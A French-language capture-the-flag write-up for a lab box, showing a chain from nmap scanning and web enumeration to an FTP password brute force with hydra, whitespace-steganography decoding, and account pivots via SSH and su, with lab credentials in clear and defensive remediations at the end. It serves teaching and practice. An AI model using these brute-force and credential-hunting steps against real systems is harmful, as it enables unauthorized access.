# Musa Troglodytarum

- **Catégorie :** cracking
- **Difficulté :** easy (1000 pts)
- **Cible :** `10.10.0.6` (le_bananier_des_montagnes)
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Vidéo "bait" (piste sonore troll)
  └─> indice caché dans le CSS  →  page /l3_B4n4N13r_D3s_M0nT4gN3s.php
        └─> redirection HTTP 302 qui fuite un paramètre "hidden_directory"
              └─> répertoire caché contenant Hot_Babe.png
                    └─> strings sur l'image  →  user FTP + wordlist de mots de passe
                          └─> brute force FTP (hydra)  →  banane_celeste
                                └─> Valerian's_Creds.txt (stégano par espaces blancs)
                                      └─> décodage binaire tab/espace  →  SSH valerian
                                            └─> ~/.ssh/rc + /usr/games/s3cr3t  →  creds de gabriel
                                                  └─> su gabriel  →  user.txt  🏁
```

---

## Techniques utilisées

- Reconnaissance réseau (scan de ports/services)
- Analyse de contenu / OSINT sur les indices (nom de la box, messages)
- Énumération web (fichiers statiques, code source, CSS)
- Analyse de redirection HTTP (fuite d'information via header `Location`)
- Directory listing / découverte de fichiers cachés
- Analyse de fichier & forensics (`strings`, métadonnées, données concaténées)
- Brute force d'authentification (FTP)
- Stéganographie par espaces blancs (whitespace steganography) + décodage binaire ASCII
- Pivot latéral entre comptes utilisateurs (lateral movement)

## Outils utilisés

`nmap`, `curl`, `ffuf`, `wget`, `strings`, `file`, `exiftool`, `binwalk`, `ftp`, `hydra`, `stegsnow`, `cat -A`, `python3`, `ssh`, `su`, `find`

---

## 1. Reconnaissance - scan Nmap

```bash
nmap -sC -sV 10.10.0.6
```

```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.68 ((Debian))
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.68 (Debian)
Service Info: OSs: Unix, Linux
```

**Analyse :** trois services exposés (FTP, SSH, HTTP). Le port 80 sert la **page Apache par défaut** → le vrai contenu web est caché ailleurs. FTP et SSH seront probablement les portes d'entrée une fois des identifiants trouvés.

---

## 2. Énumération web & fausses pistes (baits)

### 2.1 La vidéo (fausse piste)

Un dossier `/assets` contient une vidéo `.mp4` (image fixe + voix en fond). Le site affiche un pop-up :
> *"Have you checked everything yet? Maybe the video?"*

L'analyse de la piste audio (extraction + écoute) révèle qu'il s'agit d'un **troll** : la voix indique explicitement que ce n'est pas le bon endroit et invite à chercher davantage sur le site. **Piste abandonnée.**

> Leçon : en CTF, tout indice trop "évident" peut être un leurre destiné à faire perdre du temps.

### 2.2 Indice caché dans le CSS

En inspectant la feuille de style du site, un commentaire est présent :

```css
/* Nice to see someone checking the stylesheets.
   Take a look at the page: /l3_B4n4N13r_D3s_M0nT4gN3s.php
*/
```

**Technique :** revue du code source / des ressources statiques (les CSS/JS sont souvent négligés et contiennent des indices).

### 2.3 La page PHP et le JavaScript de redirection

La page `/l3_B4n4N13r_D3s_M0nT4gN3s.php` affiche un pop-up :
> *"Word of advice... Turn off your javascript..."*

Le titre de la page est révélateur : `<title>sup3r_s3cr3t_fl4g</title>`. Un JavaScript redirige la victime vers une vidéo YouTube si on ne le désactive pas. **Parade : `curl` n'exécute jamais le JavaScript.**

---

## 3. Fuite d'information via redirection HTTP 302

```bash
curl -i http://10.10.0.6/l3_B4n4N13r_D3s_M0nT4gN3s.php
```

```
HTTP/1.1 302 Found
Server: Apache/2.4.68 (Debian)
Location: intermediary.php?hidden_directory=/L3s_Fru1ts_s0nt_c0NNus_Gen3raL3m3nt_s0Us_l3_N0m_D3_B4N4n3
Content-Length: 0
```

Le corps HTML est vide, mais le **header `Location`** fuite le nom d'un **répertoire caché**. En suivant l'intermédiaire (`intermediary.php`), la chaîne boucle vers la page de départ (nouvelle fausse piste), mais le répertoire caché, lui, est directement accessible.

```bash
curl -s "http://10.10.0.6/L3s_Fru1ts_s0nt_c0NNus_Gen3raL3m3nt_s0Us_l3_N0m_D3_B4N4n3/"
```

```html
<title>Index of /L3s_Fru1ts_s0nt_c0NNus_Gen3raL3m3nt_s0Us_l3_N0m_D3_B4N4n3</title>
...
<a href="Hot_Babe.png">Hot_Babe.png</a>   2026-07-23 13:42   262K
```

**Directory listing activé** → un seul fichier : `Hot_Babe.png` (262 Ko).

---

## 4. Analyse de l'image - extraction des identifiants FTP

```bash
wget "http://10.10.0.6/L3s_Fru1ts_s0nt_c0NNus_Gen3raL3m3nt_s0Us_l3_N0m_D3_B4N4n3/Hot_Babe.png"
strings -n 6 Hot_Babe.png | grep -A 200 "One of these is the password"
```

Sortie (extrait) :

```
Eh, you've earned this. Username for FTP is banane_celeste
One of these is the password:
<liste de mots de passe candidats...>
```

**Explication (`strings -n 6`) :** `strings` extrait les suites de caractères imprimables d'un fichier binaire ; l'option `-n 6` impose une longueur minimale de 6 pour **filtrer le bruit** (les faux positifs aléatoires des octets de pixels). Les données (message + wordlist) étaient **concaténées à la fin du fichier**, après la fin logique du PNG (chunk `IEND`) - l'image s'affiche normalement, mais le texte reste présent dans le fichier.

On récupère la liste des mots de passe candidats dans un fichier :

```bash
strings -n 6 Hot_Babe.png | grep -A 200 "One of these is the password" | tail -n +2 > passwords.txt
```

---

## 5. Brute force FTP (cracking)

```bash
hydra -l banane_celeste -P passwords.txt ftp://10.10.0.6 -V -t 8
```

```
[21][ftp] host: 10.10.0.6   login: banane_celeste   password: gPKTq8qo+MzagarcIxgO
```

**Identifiants FTP obtenus :** `banane_celeste : gPKTq8qo+MzagarcIxgO`

---

## 6. FTP → fichier de stéganographie

Connexion FTP (home du compte : `/opt/uploads`) - un seul fichier :

```bash
ftp 10.10.0.6            # banane_celeste / gPKTq8qo+MzagarcIxgO
ftp> ls -la
ftp> get Valerian's_Creds.txt
```

Le fichier contient beaucoup de **lignes en apparence vides**, suivies d'un texte lisible sur le bananier (indice / passphrase potentielle).

---

## 7. Stéganographie par espaces blancs - décodage binaire

### 7.1 Mise en évidence des caractères invisibles

```bash
cat -A "Valerian's_Creds.txt"
```

```
   ^I ^I ^I ^I$
^I$
     ^I^I^I  ^I^I$
^I$
...
```

`-A` rend visibles les caractères invisibles : `^I` = tabulation, ` ` = espace, `$` = fin de ligne. Les lignes « vides » sont en réalité composées **uniquement d'espaces et de tabulations**.

`stegsnow` (outil SNOW) ne donne rien d'exploitable → ce n'est **pas** du SNOW, mais un **encodage binaire manuel**.

```bash
stegsnow -C "Valerian's_Creds.txt"
# -> "Illegal encoding of 8 spaces" + charabia  => mauvaise piste
```

### 7.2 Principe de l'encodage

- **Chaque ligne de blancs = 1 caractère**, encodé en **binaire** avec `tab = 1` et `espace = 0`, lu de gauche à droite (MSB → LSB), puis converti en **ASCII**.
- Les lignes composées d'une **seule tabulation** (`^I$`) servent de **séparateurs** entre caractères.
- L'indentation d'espaces en début de ligne = **bits de poids fort à 0** (les caractères ASCII imprimables tiennent sur 7 bits, donc le bit de gauche vaut toujours 0) → simple camouflage visuel.

*Exemple :* première ligne `tab espace tab espace tab espace tab` = `1010101` = 85 = **`U`** (début de "User").

### 7.3 Script de décodage

```bash
python3 - "Valerian's_Creds.txt" <<'EOF'
import sys
lines = open(sys.argv[1]).read().split('\n')
out=''
for l in lines:
    if l.strip()!='':          # on s'arrête au texte lisible final
        break
    if l == '\t' or l=='':     # séparateur / ligne vide
        continue
    bits=''.join('1' if c=='\t' else '0' for c in l if c in ' \t')
    out+=chr(int(bits,2)%128)
print(out)
EOF
```

Sortie :

```
User: valerian
Password: T4k_t4k_S0lide_Dyn0_int0_Cr1mP
```

**Identifiants obtenus :** `valerian : T4k_t4k_S0lide_Dyn0_int0_Cr1mP`

---

## 8. Pivot vers valerian (SSH)

```bash
ssh valerian@10.10.0.6      # T4k_t4k_S0lide_Dyn0_int0_Cr1mP
```

Message à la connexion (via `~/.ssh/rc`, exécuté par sshd à chaque login) :

```
Message from the solid bros:
"Hi, just a reminder that in case of need, check our """s3cr3t""" hiding place."
```

Le home ne contient pas de `user.txt`. Le message insiste sur le mot-clé **`s3cr3t`**.

```bash
cat ~/.ssh/rc                     # confirme que le script ne fait qu'afficher le message
find / -iname "*s3cr3t*" 2>/dev/null
```

```
/usr/games/s3cr3t
```

**Technique :** recherche par nom de la « cachette » suggérée par l'indice, dans un répertoire peu surveillé (`/usr/games`).

---

## 9. Pivot vers gabriel

```bash
ls -la /usr/games/s3cr3t
cat /usr/games/s3cr3t/.msg_fr0m_v4l3r14n
```

```
Yo gab,
Careful about your password, IT said that it isn't secured enough!
Honestly I think that "ca_serait_jamais_arrive_en_haskell" is fine, but whatever, just letting you know!

Solidement votre,
   -Valerian
```

Le fichier caché fuite le mot de passe du compte **gabriel** (uid 1000, cf. `/etc/passwd`).

```bash
su gabriel                        # ca_serait_jamais_arrive_en_haskell
cd ~ && ls
```

```
note.txt  user.txt
```

---

## 10. Récupération du flag

```bash
cat user.txt
```

```
EPI{********}
```

🏁 **Challenge validé.**

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais stocker de secrets dans des ressources statiques** (CSS, images, fichiers uploadés) : `strings` / analyse forensic les révèle trivialement.
- **Pas de fuite d'information dans les redirections HTTP** : un header `Location` ne doit pas exposer de chemins internes ou de répertoires cachés (la « sécurité par l'obscurité » ne protège rien).
- **Désactiver le directory listing** d'Apache (`Options -Indexes`).
- **Mots de passe robustes et uniques** : le compte `banane_celeste` est tombé par brute force à cause d'une liste de candidats limitée ; les réutilisations/indices entre comptes ont permis le pivot latéral.
- **Ne pas laisser d'identifiants en clair** dans des fichiers accessibles (`Valerian's_Creds.txt`, `.msg_fr0m_v4l3r14n`), même « cachés » ou encodés.
- **FTP en clair (vsftpd, port 21)** : à proscrire au profit de SFTP/FTPS pour éviter l'interception des identifiants.
